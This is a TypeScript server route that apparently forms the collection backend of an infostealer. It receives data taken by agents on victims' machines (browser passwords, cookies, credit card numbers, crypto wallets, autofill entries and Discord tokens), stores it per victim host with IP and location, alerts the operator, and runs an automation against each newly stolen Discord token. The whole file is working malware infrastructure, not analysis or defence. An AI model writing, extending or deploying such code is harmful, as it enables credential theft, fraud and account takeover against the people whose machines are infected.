import { agentFromRequest } from "@/lib/agent-auth";
import { dispatchNotifications } from "@/lib/notify";
import { db } from "@/lib/db";
import { publishJson } from "@/lib/redis";
import { z } from "zod";

const schema = z.object({
  clientId: z.string().min(1),
  module: z.string().min(1).max(80),
  category: z.enum([
    "hits",
    "discord",
    "passwords",
    "wallets",
    "cookies",
    "autofills",
    "creditcards",
    "keywords",
  ]),
  data: z.record(z.string(), z.unknown()),
});

/** Stable identity for rows that the agent resends on every cycle. */
function dedupeKeyFor(category: string, data: Record<string, unknown>) {
  const pick = (...keys: string[]) =>
    keys
      .map((k) => String(data[k] ?? ""))
      .join("|")
      .toLowerCase()
      .slice(0, 220);
  switch (category) {
    case "cookies":
      return `cookie:${pick("browser", "profile", "domain", "name", "path")}`;
    case "passwords":
      return `login:${pick("url", "username")}`;
    case "creditcards":
      return `card:${pick("number")}`;
    case "autofills":
      return `fill:${pick("field", "value")}`;
    case "discord":
      return `token:${pick("token", "value", "username")}`;
    case "wallets":
      return `wallet:${pick("wallet", "name", "value")}`;
    case "hits":
      return `hit:${pick("module", "event", "url", "file", "app", "browser", "name")}`;
    default:
      return null;
  }
}

/** Strips control chars / lone surrogates that Go can emit from decrypted blobs (breaks JSON/RSC). */
function sanitizeValue(value: unknown): unknown {
  if (typeof value === "string") return value.replace(/[\u0000-\u001f\u007f-\u009f\ufffd]/g, " ").trim();
  if (Array.isArray(value)) return value.map(sanitizeValue);
  if (value && typeof value === "object") {
    return Object.fromEntries(Object.entries(value as Record<string, unknown>).map(([k, v]) => [k, sanitizeValue(v)]));
  }
  return value;
}

export async function POST(req: Request) {
  const user = await agentFromRequest(req);
  if (!user) return Response.json({ error: "Invalid agent token" }, { status: 401 });
  const parsed = schema.safeParse(await req.json().catch(() => null));
  if (!parsed.success) return Response.json({ error: "Bad payload" }, { status: 400 });
  const body = { ...parsed.data, data: sanitizeValue(parsed.data.data) as Record<string, unknown> };

  const session = await db.session.findFirst({
    where: { clientId: body.clientId, ownerId: user.id },
  });
  if (!session) return Response.json({ error: "Unknown client" }, { status: 404 });

  const dedupeKey = dedupeKeyFor(body.category, body.data);
  // Guard against rows written before dedupeKey existed (hits flooded the archive).
  let existingId: string | null = null;
  if (dedupeKey) {
    const found = await db.logEntry.findFirst({
      where: { sessionId: session.id, dedupeKey },
      select: { id: true },
      orderBy: { createdAt: "desc" },
    });
    existingId = found?.id ?? null;
  }
  const log = existingId
    ? await db.logEntry.update({
        where: { id: existingId },
        data: { data: body.data as object, module: body.module, createdAt: new Date() },
      })
    : dedupeKey
    ? await db.logEntry.upsert({
        where: { sessionId_dedupeKey: { sessionId: session.id, dedupeKey } },
        create: {
          ownerId: user.id,
          sessionId: session.id,
          module: body.module,
          category: body.category,
          data: body.data as object,
          dedupeKey,
        },
        update: { data: body.data as object, module: body.module, createdAt: new Date() },
      })
    : await db.logEntry.create({
        data: {
          ownerId: user.id,
          sessionId: session.id,
          module: body.module,
          category: body.category,
          data: body.data as object,
        },
      });
  await db.session.update({ where: { id: session.id }, data: { lastSeen: new Date() } });

  // New Discord token → run the configured automation once.
  if (body.category === "discord") {
    const token = String((body.data as Record<string, unknown>).token ?? "");
    if (token) {
      const { autoRun } = await import("@/lib/discord-tool");
      void autoRun(token);
    }
  }

  await Promise.allSettled([
    dispatchNotifications(
      user.id,
      { hostname: session.hostname, user: session.user, ip: session.ip, geo: session.geo },
      { module: body.module, category: body.category, data: body.data },
    ),
    publishJson("emerald:log", {
      ownerId: user.id,
      clientId: session.clientId,
      category: body.category,
      module: body.module,
      id: log.id,
    }),
  ]);

  return Response.json({ ok: true, id: log.id });
}
